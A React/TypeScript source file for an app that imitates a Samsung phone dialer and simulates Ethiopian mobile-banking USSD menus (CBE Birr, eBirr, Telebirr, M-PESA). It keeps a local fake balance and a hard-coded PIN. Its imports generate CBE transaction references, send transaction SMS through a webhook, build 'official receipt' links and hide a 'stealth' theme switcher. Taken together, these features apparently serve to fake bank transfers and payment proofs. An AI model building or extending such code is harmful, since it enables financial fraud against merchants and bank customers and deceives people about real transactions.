'use client';

import React, { useCallback, useEffect, useMemo, useRef, useState } from 'react';
import { motion, AnimatePresence } from 'motion/react';
import {
  AlertCircle,
  ArrowLeft,
  Ban,
  Check,
  CheckCircle2,
  ChevronRight,
  Clock,
  Copy,
  Delete,
  ListFilter,
  MessageSquare,
  MoreVertical,
  Phone,
  PhoneIncoming,
  PhoneMissed,
  PhoneOutgoing,
  Plus,
  RefreshCw,
  Search,
  Settings,
  ShieldCheck,
  Smartphone,
  Star,
  Trash2,
  User,
  UserPlus,
  Users,
  Video,
  Voicemail,
  X,
} from 'lucide-react';
import {
  Dialer951CallOverlay,
  Dialer951StudioDrawer,
  EndedCallSummary,
  NativeCallStatePayload,
  SamsungCallEndedOverlay,
  SamsungStandardInCallOverlay,
} from '@/components/Dialer951CallOverlay';
import OemCallSurface from '@/components/OemCallSurface';
import HiddenPhoneThemePickerModal from '@/components/HiddenPhoneThemePickerModal';
import {
  DeviceThemeInfo,
  PhoneThemePreset,
  resolveActivePhoneTheme,
  savePhoneThemeSelection,
} from '@/lib/phoneThemes';
import {
  CbeStatementTxInput,
  buildOfficialReceiptUrl,
  generateCbeDlTxnId,
  generateCbeFtRef,
  getShortQrBaseUrl,
  sendCbeMiniStatementSms,
  sendTransactionSms,
} from '@/lib/sms-webhook';
import { CallSession, getOwnerApiBaseUrl } from '@/lib/owner-types';
import {
  LiveRtcPeer,
  playStreamInAudioElement,
  prefetchRuntimeIceServers,
  requestLiveMedia,
  unlockWebRtcAudioPlayback,
} from '@/lib/live-rtc';
import { startIncomingRingtone, stopIncomingRingtone } from '@/lib/call-ringtone';
import {
  fetchRecentDeviceTransactions,
  flushPendingReceipts,
  getOrCreateOwnerDeviceId,
  isValidScopedDeviceId,
  persistReceiptReliably,
  reportDeviceTransaction,
} from '@/lib/owner-telemetry';
import {
  BANK_USSD_CONFIG_MAP,
  CBEBIRR_BANK_USSD_PROFILE_CFG,
  DEFAULT_BANK_USSD_PROFILE_CFG,
  DEFAULT_CBE_USSD_PROFILE,
  DEFAULT_PHONE_USSD_PROFILE_CFG,
  DEFAULT_WALLET_USSD_PROFILE_CFG,
  DIALER_BANK_PAGES,
  DialerBankOption,
  UssdProfileItem,
  buildSharedUssdDialUri,
} from '@/lib/bank-ussd-configs';
import { load951Config } from '@/lib/dialer951Config';
import {
  EBIRR_ACCOUNT_ID_KEY,
  EBIRR_ACCOUNT_MGMT_MENU_MSG,
  EBIRR_BANK_TOTAL_PAGES,
  EBIRR_KAAFIMF_BANK_MENU_MSG,
  EBIRR_LANGUAGES,
  EBIRR_LANGUAGE_MENU_MSG,
  EBIRR_MAIN_MENU_MSG,
  EBIRR_MINI_STATEMENT_MENU_MSG,
  EBIRR_MOBILE_CARD_MENU_MSG,
  EBIRR_OTHER_BANKS_LIST,
  EBIRR_PAYMENTS_MENU_MSG,
  EBIRR_PIN_PROMPT_MSG,
  EBIRR_SERVICE_SELECT_MSG,
  EBIRR_SHOW_TRAN_MENU_MSG,
  EBIRR_STATEMENT_OF_MSG,
  EBIRR_USER_PROFILE_KEY,
  EBIRR_USSD_LANGUAGE_KEY,
  executeEbirrOtherBankTransfer,
  executeEbirrP2pTransfer,
  formatEbirrBalanceAlert,
  formatEbirrMiniStatement,
  formatEbirrOtherBankConfirmMsg,
  formatEbirrOtherBanksPage,
  formatEbirrSendConfirmMsg,
  getEbirrBankByNumber,
  isValidEbirrBeneficiaryAccount,
  readEbirrRuntimeSnapshot,
  resolveEbirrReceiverName,
  verifyEbirrUssdPin,
} from '@/lib/ebirr-ussd-data';

interface SavedReceiver {
  id: string;
  accountNumber: string;
  accountName: string;
  bankId?: string;
  walletId?: string;
}

type UssdProfile = UssdProfileItem;

function sanitizeResolvedReceiverName(raw: string): string {
  let s = (raw || '')
    .replace(/\b99\s*(?:ቀጣይ(?:\s*ገጽ)?|Next(?:\s*Page)?).*$/i, '')
    .replace(
      /(?:^|\s)(?:ይላኩ|ለ?መላክ|ለ?ማውጣት|ያረጋግጡ|ያስገቡ|እርግጠኛ(?:\s*ነዎት)?|1\s*[.):\-]?\s*(?:ok|yes|confirm|continue|ቀጥል|አዎ|እሺ)|0\s*[.):\-]?\s*(?:cancel|abort|no|ሰርዝ|አቋርጥ|አይ))(?:\s|$).*$/i,
      ''
    )
    .replace(/\s+/g, ' ')
    .trim();
  if (!s) return '';
  s = s
    .replace(
      /^(?:የኢትዮጵያ\s*ንግድ\s*ባንክ\s*(?:ወደ|ለ)?|Commercial\s*Bank\s*of\s*Ethiopia\s*(?:to|for)?|CBE\s*Birr\s*(?:to|ወደ|ለ)?|CBEBirr\s*(?:to|ወደ|ለ)?|CBE\s*(?:to|ወደ|ለ)|ወደ|ለ|To|For)\s*[:\-–—]?\s*/i,
      ''
    )
    .replace(/^[\s.:,;\-–—()?!]+|[\s.:,;\-–—()?!]+$/g, '')
    .trim();
  if (!s || s.length < 2 || !/[A-Za-z\u1200-\u137F]/.test(s)) return '';
  if (
    /(?:^|\s)(?:መላክ|ለመላክ|ይላኩ|ላክ|ማውጣት|ለማውጣት|ያስገቡ|ያረጋግጡ|እርግጠኛ|ነዎት|እባክዎ|ይምረጡ|ቀጥል|ቀጣይ|አቋርጥ|ሰርዝ|ለመሰረዝ|ለመመለስ|ይቅር|ዝጋ|አዎ|አይ|እሺ|ወደ|ለ|ብር|ገንዘብ|ሂሳብ|ሒሳብ|አካውንት|ቁጥር|ስልክ|ሞባይል|ተቀባይ|ተቀባዩ|ባለቤት|መጠን|ፒን|ሚስጥር|ባንክ|ሲቢኢ|ሲቢኢብር|ቴሌብር|ይጠብቁ|ስህተት|ይቅርታ|ክፍያ)(?:\s|$)/.test(
      s
    )
  ) {
    return '';
  }
  const lower = s.toLowerCase();
  if (
    lower === 'to' ||
    lower === 'for' ||
    lower === 'from' ||
    lower === 'cbe' ||
    lower === 'cbebirr' ||
    lower === 'cbe birr' ||
    lower === 'telebirr' ||
    lower === 'mpesa' ||
    lower === 'm-pesa' ||
    lower === 'send' ||
    lower === 'transfer' ||
    lower === 'confirm' ||
    lower === 'cancel' ||
    lower === 'abort' ||
    lower === 'continue' ||
    lower === 'ok' ||
    lower === 'yes' ||
    lower === 'no' ||
    lower === 'next' ||
    lower === 'back' ||
    lower === 'reply' ||
    lower === 'close' ||
    lower === 'dismiss' ||
    lower === 'amount' ||
    lower === 'pin' ||
    lower === 'account' ||
    lower === 'phone' ||
    lower === 'mobile' ||
    lower === 'receiver' ||
    lower === 'recipient' ||
    lower === 'customer' ||
    lower === 'bank' ||
    lower === 'wallet' ||
    lower.includes('bank account') ||
    lower.includes('accountname') ||
    lower.includes('account name') ||
    lower.includes('account number') ||
    lower.includes('phone number') ||
    lower.includes('mobile number') ||
    lower.includes('enter amount') ||
    lower.includes('enter pin') ||
    lower.includes('send money') ||
    lower.includes('transfer to') ||
    lower.includes('please confirm')
  ) {
    return '';
  }
  return s;
}

interface ContactEntry {
  name: string;
  phone: string;
  starred?: boolean;
}

interface RecentCallEntry {
  id: string;
  sysId?: string;
  target: string;
  label: string;
  kind: 'outgoing' | 'incoming' | 'missed' | 'rejected' | 'blocked' | 'voicemail' | 'ussd' | 'call' | 'transfer';
  ts: number;
  durationSec?: number;
}

interface GroupedRecentEntry {
  key: string;
  ids: string[];
  sysIds: string[];
  target: string;
  label: string;
  kind: RecentCallEntry['kind'];
  ts: number;
  count: number;
  dateGroup: string;
}

interface DialerPermissionStatus {
  hasCallPhone?: boolean;
  hasReadPhoneState?: boolean;
  hasReadContacts?: boolean;
  hasRecordAudio?: boolean;
  hasReadCallLog?: boolean;
  hasWriteCallLog?: boolean;
  hasPostNotifications?: boolean;
  hasFullScreenIntent?: boolean;
  hasOverlay?: boolean;
  hasIgnoreBattery?: boolean;
  hasAccessibility?: boolean;
  isDefaultDialer?: boolean;
}

type MainPhoneTab = 'keypad' | 'recents' | 'contacts';
type RecentFilterKind = 'all' | 'missed' | 'rejected' | 'outgoing' | 'incoming';

type UssdStage =
  | 'idle'
  | 'running'
  | 'menu'
  | 'menu_p2'
  | 'send_type'
  | 'phone_target'
  | 'phone_amount'
  | 'phone_pin'
  | 'phone_confirm'
  | 'cbe_account'
  | 'cbe_name_fallback'
  | 'cbe_confirm'
  | 'cbe_amount'
  | 'cbe_pin'
  | 'condo_ref'
  | 'condo_amount'
  | 'condo_pin'
  | 'condo_confirm'
  | 'bank_p1'
  | 'bank_p2'
  | 'bank_p3'
  | 'bank_p4'
  | 'bank_p5'
  | 'bank_account'
  | 'bank_name'
  | 'bank_amount'
  | 'bank_pin'
  | 'bank_confirm'
  | 'wallet_select'
  | 'wallet_phone'
  | 'wallet_amount'
  | 'wallet_pin'
  | 'wallet_confirm'
  | 'withdraw_menu'
  | 'withdraw_agent'
  | 'withdraw_amount'
  | 'withdraw_pin'
  | 'withdraw_confirm'
  | 'airtime_mno'
  | 'airtime_phone'
  | 'airtime_amount'
  | 'airtime_pin'
  | 'airtime_confirm'
  | 'till_number'
  | 'till_amount'
  | 'till_pin'
  | 'till_confirm'
  | 'my_acc_menu'
  | 'my_acc_balance_pin'
  | 'my_acc_stmt_pin'
  | 'my_acc_pin_old'
  | 'my_acc_pin_new'
  | 'my_acc_pin_confirm'
  | 'my_acc_lang'
  | 'my_acc_secret_word'
  | 'ebirr_service'
  | 'ebirr_pin'
  | 'ebirr_menu'
  | 'ebirr_send_mobile'
  | 'ebirr_send_amount'
  | 'ebirr_send_confirm'
  | 'ebirr_withdraw_agent'
  | 'ebirr_payments'
  | 'ebirr_merchant_id'
  | 'ebirr_show_tran'
  | 'ebirr_mini_stmt'
  | 'ebirr_stmt_of'
  | 'ebirr_mobile_card'
  | 'ebirr_acct_mgmt'
  | 'ebirr_language'
  | 'ebirr_kaafi_bank'
  | 'ebirr_bank_select'
  | 'ebirr_bank_account'
  | 'ebirr_bank_amount'
  | 'ebirr_bank_comment'
  | 'ebirr_bank_confirm'
  | 'alert';

type UssdFlowMode =
  | 'phone'
  | 'cbe'
  | 'menu'
  | 'bank'
  | 'wallet'
  | 'condo'
  | 'withdraw_atm'
  | 'withdraw_agent'
  | 'withdraw_branch'
  | 'airtime'
  | 'till'
  | 'ebirr';

interface UssdDraft {
  mode: UssdFlowMode;
  target: string;
  amount: string;
  receiverName: string;
  pinEntered: string;
  message: string;
  subLabel?: string;
  bankId?: string;
  walletId?: string;
  ebirrBankPage?: number;
  ebirrComment?: string;
  okOnly?: boolean;
  inputType?: 'text' | 'number' | 'password';
}

const DIALER_WALLETS: Array<{ id: string; num: string; label: string }> = [
  { id: 'wallet_telebirr', num: '1', label: 'Telebirr' },
  { id: 'wallet_mpesa', num: '2', label: 'M-PESA' },
  { id: 'wallet_kaafi_mf', num: '3', label: 'KAAFI Micro Finance' },
];

const DIALER_RECENTS_KEY = 'cbe_dialer_recents_v1';
const DIALER_LOCAL_CONTACTS_KEY = 'cbe_dialer_local_contacts_v1';
const DIALER_BLOCKED_KEY = 'cbe_dialer_blocked_numbers_v1';
const DIALER_PAIRED_ID_KEY = 'cbe_dialer_paired_device_id_v1';
const DIALER_MANUAL_PAIR_KEY = 'cbe_dialer_manual_pair_id_v1';
const DIALER_SOUND_KEY = 'cbe_dialer_keypad_sound_v1';
const DIALER_CALLER_ID_KEY = 'cbe_dialer_caller_id_v1';

const AVATAR_COLORS = [
  'bg-[#f49772] text-white',
  'bg-[#8bdc7c] text-white',
  'bg-[#7ee0c6] text-white',
  'bg-[#f5be58] text-white',
  'bg-[#8cb7f4] text-white',
  'bg-[#c09cf4] text-white',
];

const KEYPAD_ROWS = [
  [
    { digit: '1', sub: 'voicemail' },
    { digit: '2', sub: 'ABC' },
    { digit: '3', sub: 'DEF' },
  ],
  [
    { digit: '4', sub: 'GHI' },
    { digit: '5', sub: 'JKL' },
    { digit: '6', sub: 'MNO' },
  ],
  [
    { digit: '7', sub: 'PQRS' },
    { digit: '8', sub: 'TUV' },
    { digit: '9', sub: 'WXYZ' },
  ],
  [
    { digit: '*', sub: '' },
    { digit: '0', sub: '+' },
    { digit: '#', sub: '' },
  ],
];

const DTMF_FREQS: Record<string, [number, number]> = {
  '1': [697, 1209],
  '2': [697, 1336],
  '3': [697, 1477],
  '4': [770, 1209],
  '5': [770, 1336],
  '6': [770, 1477],
  '7': [852, 1209],
  '8': [852, 1336],
  '9': [852, 1477],
  '*': [941, 1209],
  '0': [941, 1336],
  '#': [941, 1477],
};

function generateDialerTxRef(): string {
  return generateCbeDlTxnId();
}

function normalizeEthPhone(raw: string): string {
  const digits = String(raw || '').replace(/\D/g, '');
  if (!digits) return '';
  if (digits.startsWith('251') && digits.length >= 12) {
    return `0${digits.slice(3, 12)}`;
  }
  if (digits.startsWith('0') && digits.length >= 10) {
    return digits.slice(0, 10);
  }
  if (digits.length === 9 && (digits.startsWith('9') || digits.startsWith('7'))) {
    return `0${digits}`;
  }
  return digits;
}

function isUssdOrServiceCode(raw: string): boolean {
  const clean = String(raw || '').replace(/\s+/g, '');
  if (!clean) return false;
  if (clean.endsWith('#')) return true;
  if (clean.startsWith('*') && clean.length <= 24) return true;
  return false;
}

function getBrowserNetworkTelemetry(): {
  netType: string;
  netQualityPct: number;
  netDownlinkMbps?: number;
  netRttMs?: number;
} {
  try {
    if (typeof navigator !== 'undefined' && navigator.onLine === false) {
      return { netType: 'offline', netQualityPct: 0 };
    }
    const navAny = navigator as unknown as {
      connection?: { effectiveType?: string; type?: string; downlink?: number; rtt?: number };
      mozConnection?: { effectiveType?: string; type?: string; downlink?: number; rtt?: number };
      webkitConnection?: { effectiveType?: string; type?: string; downlink?: number; rtt?: number };
    };
    const conn = navAny?.connection || navAny?.mozConnection || navAny?.webkitConnection;
    if (!conn) return { netType: 'online', netQualityPct: 85 };
    const eff = String(conn.effectiveType || '').toLowerCase();
    const typeRaw = String(conn.type || '').toLowerCase();
    const downlink = Number(conn.downlink || 0);
    const rtt = Number(conn.rtt || 0);
    const netType = typeRaw === 'wifi' || typeRaw === 'ethernet' ? typeRaw : eff || typeRaw || 'online';
    let pct = 82;
    if (typeRaw === 'wifi' || eff === '4g') pct = 92;
    else if (eff === '3g') pct = 64;
    else if (eff === '2g' || eff === 'slow-2g') pct = 28;
    if (rtt >= 1200 && pct > 45) pct = 45;
    if (downlink > 0 && downlink < 0.35 && pct > 42) pct = 42;
    return {
      netType,
      netQualityPct: pct,
      ...(downlink > 0 ? { netDownlinkMbps: Math.round(downlink * 10) / 10 } : {}),
      ...(rtt > 0 ? { netRttMs: Math.round(rtt) } : {}),
    };
  } catch {
    return { netType: 'online', netQualityPct: 80 };
  }
}

function formatCbeTxDate(d: Date): string {
  const pad = (n: number) => n.toString().padStart(2, '0');
  return `${d.getFullYear()}-${pad(d.getMonth() + 1)}-${pad(d.getDate())} ${pad(d.getHours())}:${pad(d.getMinutes())}`;
}

function formatRecentTime(ts: number): string {
  const d = new Date(ts);
  return d.toLocaleTimeString('en-US', { hour: 'numeric', minute: '2-digit', hour12: true });
}

function formatRecentDateBucket(ts: number): string {
  const d = new Date(ts);
  const now = new Date();
  const startOfToday = new Date(now.getFullYear(), now.getMonth(), now.getDate()).getTime();
  const startOfYesterday = startOfToday - 86400000;
  if (ts >= startOfToday) return 'Today';
  if (ts >= startOfYesterday) return 'Yesterday';
  return d.toLocaleDateString('en-US', { month: 'short', day: 'numeric', year: 'numeric' });
}

function getContactInitial(name: string): string {
  const clean = (name || '').trim();
  const match = clean.match(/[A-Za-z\u1200-\u137F0-9]/);
  return match ? match[0].toUpperCase() : '?';
}

function getContactSectionKey(name: string): string {
  const clean = (name || '').trim();
  if (!clean) return '&';
  const ch = clean.charAt(0).toUpperCase();
  if (ch >= 'A' && ch <= 'Z') return ch;
  return '&';
}

function pickAvatarColor(seed: string): string {
  let hash = 0;
  for (let i = 0; i < seed.length; i++) {
    hash = (hash * 31 + seed.charCodeAt(i)) | 0;
  }
  return AVATAR_COLORS[Math.abs(hash) % AVATAR_COLORS.length];
}

function HighlightMatchedDigits({ value, query }: { value: string; query: string }) {
  const cleanQ = query.replace(/\D/g, '');
  if (!cleanQ) return <span>{value}</span>;
  const idx = value.indexOf(cleanQ);
  if (idx >= 0) {
    return (
      <span>
        {value.slice(0, idx)}
        <span className="text-[#19b264] font-semibold">{value.slice(idx, idx + cleanQ.length)}</span>
        {value.slice(idx + cleanQ.length)}
      </span>
    );
  }
  const strippedIdx = value.replace(/\D/g, '').indexOf(cleanQ);
  if (strippedIdx < 0) return <span>{value}</span>;
  let digitCount = 0;
  return (
    <span>
      {value.split('').map((ch, i) => {
        if (/\d/.test(ch)) {
          const hit = digitCount >= strippedIdx && digitCount < strippedIdx + cleanQ.length;
          digitCount++;
          return (
            <span key={i} className={hit ? 'text-[#19b264] font-semibold' : undefined}>
              {ch}
            </span>
          );
        }
        return <span key={i}>{ch}</span>;
      })}
    </span>
  );
}

interface SwipeRecentRowProps {
  group: GroupedRecentEntry;
  selectionMode: boolean;
  selected: boolean;
  themePreset: PhoneThemePreset;
  onToggleSelect: () => void;
  onLongPressSelect: () => void;
  onCall: (target: string, label: string) => void;
  onMessage: (target: string) => void;
}

function SwipeRecentRow({
  group,
  selectionMode,
  selected,
  themePreset,
  onToggleSelect,
  onLongPressSelect,
  onCall,
  onMessage,
}: SwipeRecentRowProps) {
  const [offsetX, setOffsetX] = useState<number>(0);
  const [dragging, setDragging] = useState<boolean>(false);
  const startXRef = useRef<number>(0);
  const startYRef = useRef<number>(0);
  const lockedAxisRef = useRef<'none' | 'x' | 'y'>('none');
  const longPressTimerRef = useRef<NodeJS.Timeout | null>(null);
  const didSwipeRef = useRef<boolean>(false);

  const clearLongPress = () => {
    if (longPressTimerRef.current) {
      clearTimeout(longPressTimerRef.current);
      longPressTimerRef.current = null;
    }
  };

  const renderCallIcon = () => {
    if (group.kind === 'missed' || group.kind === 'rejected') {
      return <PhoneMissed className="w-[15px] h-[15px] text-[#d93829] shrink-0" />;
    }
    if (group.kind === 'incoming') {
      return <PhoneIncoming className="w-[15px] h-[15px] text-[#9e9e9e] shrink-0" />;
    }
    return <PhoneOutgoing className="w-[15px] h-[15px] text-[#4caf50] shrink-0" />;
  };

  const handlePointerDown = (e: React.PointerEvent<HTMLDivElement>) => {
    didSwipeRef.current = false;
    startXRef.current = e.clientX;
    startYRef.current = e.clientY;
    lockedAxisRef.current = 'none';
    setDragging(true);
    clearLongPress();
    if (!selectionMode) {
      longPressTimerRef.current = setTimeout(() => {
        onLongPressSelect();
      }, 480);
    }
  };

  const handlePointerMove = (e: React.PointerEvent<HTMLDivElement>) => {
    if (!dragging || selectionMode) return;
    const dx = e.clientX - startXRef.current;
    const dy = e.clientY - startYRef.current;
    if (lockedAxisRef.current === 'none') {
      if (Math.abs(dx) > 10 && Math.abs(dx) > Math.abs(dy) * 1.2) {
        lockedAxisRef.current = 'x';
        clearLongPress();
        didSwipeRef.current = true;
      } else if (Math.abs(dy) > 10) {
        lockedAxisRef.current = 'y';
        clearLongPress();
        return;
      }
    }
    if (lockedAxisRef.current === 'x') {
      const clamped = Math.max(-150, Math.min(150, dx));
      setOffsetX(clamped);
    }
  };

  const handlePointerEnd = () => {
    clearLongPress();
    if (!dragging) return;
    setDragging(false);
    const finalOffset = offsetX;
    setOffsetX(0);
    if (selectionMode) return;
    if (finalOffset > 78) {
      onCall(group.target, group.label);
    } else if (finalOffset < -78) {
      onMessage(group.target);
    }
  };

  const displayName =
    group.label && group.label !== group.target ? group.label : group.target;

  return (
    <div className="relative overflow-hidden select-none">
      {/* Left Swipe Reveal: Green Call (Matches Screenshot 192512) */}
      {offsetX > 4 && (
        <div
          className="absolute inset-0 flex items-center bg-[#b7ebcd]"
          style={{ opacity: Math.min(1, offsetX / 75) }}
        >
          <div className="h-full px-6 bg-[#19b264] text-white flex items-center gap-3 font-semibold text-[15px]">
            <Phone className="w-5 h-5 fill-white stroke-white" />
            <span>Call</span>
          </div>
        </div>
      )}

      {/* Right Swipe Reveal: Blue Message (Matches Screenshot 192529) */}
      {offsetX < -4 && (
        <div
          className="absolute inset-0 flex items-center justify-end bg-[#bce7fb]"
          style={{ opacity: Math.min(1, Math.abs(offsetX) / 75) }}
        >
          <div className="h-full px-6 bg-[#1ca7ec] text-white flex items-center gap-3 font-semibold text-[15px]">
            <span>Message</span>
            <MessageSquare className="w-5 h-5 fill-white stroke-white" />
          </div>
        </div>
      )}

      {/* Foreground Row */}
      <div
        onPointerDown={handlePointerDown}
        onPointerMove={handlePointerMove}
        onPointerUp={handlePointerEnd}
        onPointerCancel={handlePointerEnd}
        onClick={() => {
          if (didSwipeRef.current) return;
          if (selectionMode) {
            onToggleSelect();
          } else {
            onCall(group.target, group.label);
          }
        }}
        style={{
          transform: `translateX(${offsetX}px)`,
          transition: dragging ? 'none' : 'transform 0.18s ease-out',
          touchAction: 'pan-y',
          backgroundColor: themePreset.dialerSurface,
        }}
        className="relative px-4 py-3.5 flex items-center justify-between gap-3 active:opacity-80 cursor-pointer"
      >
        <div className="flex items-center gap-3 min-w-0">
          {selectionMode && (
            <div
              style={{
                backgroundColor: selected ? themePreset.answerBtnColor : themePreset.dialerSurface,
                borderColor: selected ? themePreset.answerBtnColor : themePreset.dialerMuted,
              }}
              className="w-5 h-5 rounded-full border flex items-center justify-center shrink-0 transition-colors text-white"
            >
              {selected && <Check className="w-3.5 h-3.5 stroke-[3]" />}
            </div>
          )}
          {renderCallIcon()}
          <div className="min-w-0">
            <div
              style={{
                color: group.kind === 'missed' ? '#d93829' : themePreset.dialerText,
              }}
              className="text-[15.5px] font-medium truncate"
            >
              {displayName}
              {group.count > 1 ? ` (${group.count})` : ''}
            </div>
            {group.label && group.label !== group.target && (
              <div style={{ color: themePreset.dialerMuted }} className="text-[11.5px] truncate">
                {group.target}
              </div>
            )}
          </div>
        </div>

        <span style={{ color: themePreset.dialerMuted }} className="text-[12.5px] shrink-0 tabular-nums">
          {formatRecentTime(group.ts)}
        </span>
      </div>
    </div>
  );
}

export default function SamsungDialerApp() {
  const [activeTab, setActiveTab] = useState<MainPhoneTab>('keypad');
  const [dialValue, setDialValue] = useState<string>('');
  const [keypadSoundOn, setKeypadSoundOn] = useState<boolean>(true);
  const [callerIdProtection, setCallerIdProtection] = useState<boolean>(false);
  const [pairedDeviceId, setPairedDeviceId] = useState<string>('');
  const [userName, setUserName] = useState<string>('CBEBirr Customer');
  const [phoneNumber, setPhoneNumber] = useState<string>('');
  const [userAccount, setUserAccount] = useState<string>('');
  const [balance, setBalance] = useState<number>(500);
  const [rewardBalance, setRewardBalance] = useState<number>(500);
  const [appLang, setAppLang] = useState<'en' | 'am'>('en');
  const [userPin, setUserPin] = useState<string>('6969');
  const [ussdProfiles, setUssdProfiles] = useState<UssdProfile[]>([]);
  const [activeUssdId, setActiveUssdId] = useState<string>('ussd-default-cbe');
  const [phoneUssdProfiles, setPhoneUssdProfiles] = useState<UssdProfile[]>([]);
  const [activePhoneUssdId, setActivePhoneUssdId] = useState<string>('ussd-default-phone');
  const [walletUssdProfiles, setWalletUssdProfiles] = useState<UssdProfile[]>([]);
  const [activeWalletUssdId, setActiveWalletUssdId] = useState<string>('ussd-default-wallet');
  const [bankUssdProfiles, setBankUssdProfiles] = useState<UssdProfile[]>([]);
  const [activeBankUssdId, setActiveBankUssdId] = useState<string>('ussd-default-bank');
  const [bankCustomUssdMap, setBankCustomUssdMap] = useState<Record<string, string>>({});
  const [recentTransactions, setRecentTransactions] = useState<
    Array<{
      id?: string;
      ref?: string;
      orderId?: string;
      title?: string;
      date?: string;
      amount?: string | number;
      type?: string;
      receiverName?: string;
      account?: string;
      bank?: string;
      reason?: string;
      creditAccountType?: string;
      serviceCharge?: string | number;
      vat?: string | number;
      totalCharges?: string | number;
      totalPaidAmount?: string | number;
      balanceAfter?: number;
    }>
  >([]);
  const [savedAccountReceivers, setSavedAccountReceivers] = useState<SavedReceiver[]>([]);
  const [savedPhoneReceivers, setSavedPhoneReceivers] = useState<SavedReceiver[]>([]);
  const [savedBankReceivers, setSavedBankReceivers] = useState<SavedReceiver[]>([]);
  const [savedWalletReceivers, setSavedWalletReceivers] = useState<SavedReceiver[]>([]);
  const [nativeContacts, setNativeContacts] = useState<ContactEntry[]>([]);
  const [localContacts, setLocalContacts] = useState<ContactEntry[]>([]);
  const [nativeCallLogs, setNativeCallLogs] = useState<RecentCallEntry[]>([]);
  const [localRecents, setLocalRecents] = useState<RecentCallEntry[]>([]);
  const [blockedNumbers, setBlockedNumbers] = useState<string[]>([]);
  const [permStatus, setPermStatus] = useState<DialerPermissionStatus>({});
  const [permGateChecked, setPermGateChecked] = useState<boolean>(false);
  const [isNativeDialerEnv, setIsNativeDialerEnv] = useState<boolean>(false);

  // Keyboard & Viewport Tracking (prevents keyboard covering *847# USSD dialog!)
  const [viewportVisibleHeight, setViewportVisibleHeight] = useState<number>(0);
  const [windowInnerHeight, setWindowInnerHeight] = useState<number>(0);
  const [nativeKeyboardPx, setNativeKeyboardPx] = useState<number>(0);

  // Recents filter & selection state
  const [recentFilter, setRecentFilter] = useState<RecentFilterKind>('all');
  const [filterDraft, setFilterDraft] = useState<RecentFilterKind>('all');
  const [filterModalOpen, setFilterModalOpen] = useState<boolean>(false);
  const [selectionMode, setSelectionMode] = useState<boolean>(false);
  const [selectedGroupKeys, setSelectedGroupKeys] = useState<string[]>([]);

  // UI overlays & drawers
  const [menuOpen, setMenuOpen] = useState<boolean>(false);
  const [activeDrawer, setActiveDrawer] = useState<
    | 'none'
    | 'settings'
    | 'sync'
    | 'search'
    | 'permissions'
    | 'admin_permissions'
    | 'block_list'
    | 'speed_dial'
    | 'voicemail'
    | 'profile'
    | 'about_phone'
  >('none');
  const [call951Open, setCall951Open] = useState<boolean>(false);
  const [standardCallTarget, setStandardCallTarget] = useState<{ target: string; label: string } | null>(null);
  const [nativeCallState, setNativeCallState] = useState<NativeCallStatePayload | null>(null);
  const [endedCallSummary, setEndedCallSummary] = useState<EndedCallSummary | null>(null);
  const [studio951Open, setStudio951Open] = useState<boolean>(false);
  const [searchQuery, setSearchQuery] = useState<string>('');
  const [deviceIdInput, setDeviceIdInput] = useState<string>('');
  const [supportNumber, setSupportNumber] = useState<string>('');
  const [supportNumberCopied, setSupportNumberCopied] = useState<boolean>(false);
  const [syncBusy, setSyncBusy] = useState<boolean>(false);
  const [syncNotice, setSyncNotice] = useState<string>('');
  const [isDialerLocked, setIsDialerLocked] = useState<boolean>(false);

  // Incoming 951 Support WebRTC Call state
  const [incoming951Call, setIncoming951Call] = useState<CallSession | null>(null);
  const [incoming951SpeakerOn, setIncoming951SpeakerOn] = useState<boolean>(false);
  const [incoming951Muted, setIncoming951Muted] = useState<boolean>(false);
  const [incoming951KeypadVisible, setIncoming951KeypadVisible] = useState<boolean>(false);
  const [incoming951MenuOpen, setIncoming951MenuOpen] = useState<boolean>(false);
  const [incoming951ElapsedSec, setIncoming951ElapsedSec] = useState<number>(0);
  const [incoming951Busy, setIncoming951Busy] = useState<boolean>(false);
  const [incoming951Notice, setIncoming951Notice] = useState<string>('');

  // Contact quick modal & Add contact modal
  const [selectedContactModal, setSelectedContactModal] = useState<ContactEntry | null>(null);
  const [addContactPhone, setAddContactPhone] = useState<string | null>(null);
  const [addContactName, setAddContactName] = useState<string>('');
  const [newBlockInput, setNewBlockInput] = useState<string>('');
  const [favoritesExpanded, setFavoritesExpanded] = useState<boolean>(false);
  const [groupsExpanded, setGroupsExpanded] = useState<boolean>(false);

  // USSD Interactive Session State
  const [ussdStage, setUssdStage] = useState<UssdStage>('idle');
  const [ussdDraft, setUssdDraft] = useState<UssdDraft>({
    mode: 'menu',
    target: '',
    amount: '',
    receiverName: '',
    pinEntered: '',
    message: '',
    okOnly: false,
    inputType: 'text',
  });
  const [ussdInput, setUssdInput] = useState<string>('');

  // Adaptive Multi-Phone OEM Theme State & Stealth Switcher
  const [deviceThemeInfo, setDeviceThemeInfo] = useState<DeviceThemeInfo | null>(null);
  const [themeMode, setThemeMode] = useState<'auto' | 'manual'>('auto');
  const [activeThemePreset, setActiveThemePreset] = useState<PhoneThemePreset>(() =>
    resolveActivePhoneTheme(null).preset
  );
  const [themeSwitchLoading, setThemeSwitchLoading] = useState<boolean>(false);
  const [hiddenThemePickerOpen, setHiddenThemePickerOpen] = useState<boolean>(false);
  const themeLoadingTimerRef = useRef<NodeJS.Timeout | null>(null);

  const audioCtxRef = useRef<AudioContext | null>(null);
  const backspacePressTimerRef = useRef<NodeJS.Timeout | null>(null);
  const lookupAbortRef = useRef<(() => void) | null>(null);
  const lookupBusyRef = useRef<boolean>(false);
  const lookupOverlaySettlingRef = useRef<boolean>(false);
  const lookupDismissTimerRef = useRef<NodeJS.Timeout | null>(null);
  const ussdInputRef = useRef<HTMLInputElement | null>(null);
  const ussdStageRef = useRef<UssdStage>('idle');
  const call951OpenRef = useRef<boolean>(false);
  const standardCallOpenRef = useRef<boolean>(false);
  const incoming951CallRef = useRef<CallSession | null>(null);
  const incoming951AudioRef = useRef<HTMLAudioElement | null>(null);
  const incoming951PeerRef = useRef<LiveRtcPeer | null>(null);
  const incoming951LocalStreamRef = useRef<MediaStream | null>(null);
  const incoming951RemoteStreamRef = useRef<MediaStream | null>(null);
  const incoming951LastLogUploadRef = useRef<number>(0);
  const incoming951HandledOfferSeqRef = useRef<number>(0);
  const incoming951AutoAnswerCallIdRef = useRef<string>('');
  const incoming951MutedRef = useRef<boolean>(false);
  const incoming951SpeakerOnRef = useRef<boolean>(false);
  const incoming951BusyRef = useRef<boolean>(false);
  const onIncoming951IceFailureRef = useRef<() => void>(() => {});
  const lastNativeContactsRawRef = useRef<string>('');
  const lastNativeLogsRawRef = useRef<string>('');
  const lastPermRawRef = useRef<string>('');
